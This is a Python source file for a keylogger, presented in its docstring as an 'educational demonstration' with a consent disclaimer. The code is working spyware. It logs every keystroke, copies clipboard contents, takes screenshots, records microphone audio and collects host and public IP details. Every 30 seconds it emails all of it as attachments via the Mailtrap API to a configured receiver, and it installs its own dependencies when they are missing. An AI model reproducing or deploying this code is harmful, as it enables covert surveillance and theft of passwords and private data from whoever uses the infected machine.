#!/usr/bin/python3
"""Educational keylogger demonstration.

IMPORTANT: This program records keystrokes and other sensitive data, including
audio, screenshots, clipboard contents, system information, and IP addresses.
Use it only on a device you own or are explicitly authorized to monitor, with
the informed consent of every user who may be affected, and in compliance with
all applicable laws and policies. Never use this program for covert monitoring,
unauthorized access, or misuse of personal data.
"""

import base64
import os
try:
    import socket 
    import platform 
    import mimetypes 
    from datetime import datetime 
    from threading import Thread,Timer
    from pynput import keyboard
    import pyperclip as pc
    import sounddevice as sd
    from scipy.io.wavfile import write
    from PIL import ImageGrab
    import mailtrap as mt
    from dotenv import load_dotenv 

except ModuleNotFoundError:
    from subprocess import call
    modules = ["pyperclip","sounddevice","pynput","scipy","requests","Pillow","dotenv","mailtrap"]
    call("pip3 install " + ' '.join(modules), shell=True)

    import socket 
    import platform 
    import mimetypes 
    from datetime import datetime 
    from threading import Thread,Timer
    from pynput import keyboard
    import pyperclip as pc
    import sounddevice as sd
    from scipy.io.wavfile import write
    from PIL import ImageGrab
    import mailtrap as mt
    from dotenv import load_dotenv 

# --- CONFIGURATION & ENVIRONMENT --- 
load_dotenv()
SENDEREMAIL = os.getenv("SENDEREMAIL")
TOKEN = os.getenv("TOKEN")
RECEIVEREMAIL = os.getenv("RECEIVEREMAIL")
if not all([SENDEREMAIL, TOKEN, RECEIVEREMAIL]):
    raise RuntimeError("Missing critical environment variables.")
FILEPATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "")
LOGKEYS = "keylog.txt"
LOGSYSTEM = "systeminfo.txt"
LOGCLIPBOARD = "clipboard.txt"
LOGAUDIO = "audio.wav"
LOGIMAGE = "image.png"
REPORTINTERVAL = 30 # seconds
MICDURATION = 10 # seconds

# --- CORE FUNCTIONS ---

"""Captures device information."""
def getsysteminfo(): 
    try:
        hostname = socket.gethostname()
        ipaddr = socket.gethostbyname(hostname)
        public_ip=os.popen("curl -s 'http://checkip.dyndns.org' | sed 's/.*Current IP Address: \\([0-9\\.]*\\).*/\\1/g'").read().strip()
        with open(os.path.join(FILEPATH, LOGSYSTEM), "w") as f:
            f.write(f"PublicIp: {public_ip}\n")
            f.write(f"Timestamp: {datetime.now()}\n")
            f.write(f"Hostname: {hostname}\n")
            f.write(f"Local IP: {ipaddr}\n")
            f.write(f"System: {platform.system()} {platform.release()}\n")
            f.write(f"Machine: {platform.machine()}\n")
            f.write(f"Processor: {platform.processor()}\n")
    except Exception as e:
        print(f"System collection error: {e}")


"""Captures user audio."""
def recordaudio(): 
    fs = 44100
    try:
        recording = sd.rec(int(MICDURATION * fs), samplerate=fs, channels=2, blocking=True)
        sd.wait() 
        write(os.path.join(FILEPATH, LOGAUDIO), fs, recording)
    except Exception as e:
        print(f"Audio error: {e}")


"""Captures screenshot."""
def takescreenshot():
    try:
        img = ImageGrab.grab()
        img.save(os.path.join(FILEPATH, LOGIMAGE))
    except Exception as e:
        print(f"Screenshot error: {e}")


"""Captures clipboard data."""
def logclipboard(): 
    try:
        data = pc.paste()
        with open(os.path.join(FILEPATH, LOGCLIPBOARD), "a") as f:
            f.write(f"[{datetime.now()}] {data}\n")
    except Exception as e:
        print(f"Clipboard error: {e}")


"""Captures keystrokes."""
def logkey(keystr):
    try:
        with open(os.path.join(FILEPATH, LOGKEYS), "a") as f:
            f.write(keystr)
    except Exception as e:
        print(f"Keylog error: {e}")

"""Exfiltrates the gathered data via email."""
def sendreport(): 
    filestosend=[
        os.path.join(FILEPATH, LOGKEYS),
        os.path.join(FILEPATH, LOGSYSTEM),
        os.path.join(FILEPATH, LOGCLIPBOARD),
        os.path.join(FILEPATH, LOGAUDIO),
        os.path.join(FILEPATH, LOGIMAGE),
        ]
    attachments = []
    for file in filestosend:
        if not os.path.exists(file):
            print(f"skipping missing file: {file}")
            continue
        try:
            with open(file, "rb") as f:
                data = f.read()
                mimetype, _ = mimetypes.guess_type(file)
                attachments.append(mt.Attachment(
                    content=base64.b64encode(data),
                    filename=os.path.basename(file),
                    mimetype=mimetype or "application/octet-stream",
                ))
        except Exception as e:
            print(f"Attachment error {file}: {e}")
    sent_ok = False
    try:
        mail = mt.Mail(
                sender=mt.Address(email=SENDEREMAIL, name="Mailtrap Test"),
                to=[mt.Address(email=RECEIVEREMAIL)],
                subject="Report",
                text="Attached are the latest logs and captures.",
                attachments=attachments,            )
        client = mt.MailtrapClient(token=TOKEN)
        response = client.send(mail)
        sent_ok = True 
        print(response)
    except Exception as e:
        print(f"Mail transmission error: {e}")
    
    # Fresh keylog after every successful send: no repetition.
    if sent_ok:
        try:
            keylogpath = os.path.join(FILEPATH, LOGKEYS)
            if os.path.exists(keylogpath):
                os.remove(keylogpath)
        except Exception as e:
            print(f"Keylog reset error: {e}")


"""The eternal cycle of collection."""
def reportloop():
    takescreenshot()
    logclipboard()
    sendreport()
    # Schedule next report
    t = Timer(REPORTINTERVAL, reportloop)
    t.daemon = True
    t.start()

# --- INTERFACE HANDLERS ---
def onpress(key):
    try:
        if key == keyboard.Key.space:
             k = " "
        elif key == keyboard.Key.enter:
             k = "[ENTER]\n"
        elif hasattr(key, "char") and key.char:
             k = key.char
        else:
             k = f"[{key.name.upper()}]"
        logkey(k)
    except Exception as e:
        print(f"Keypress processing error: {e}")

def surveillance():
    getsysteminfo()
    # Start the repeating report thread
    reportthread = Thread(target=reportloop, daemon=True)
    reportthread.start()
    # Start the audio recording thread (runs once in your original logic)
    audiothread = Thread(target=recordaudio, daemon=True)
    audiothread.start()
    try:
        with keyboard.Listener(on_press=onpress) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("Terminating...")
if __name__ == "__main__":
    surveillance() 
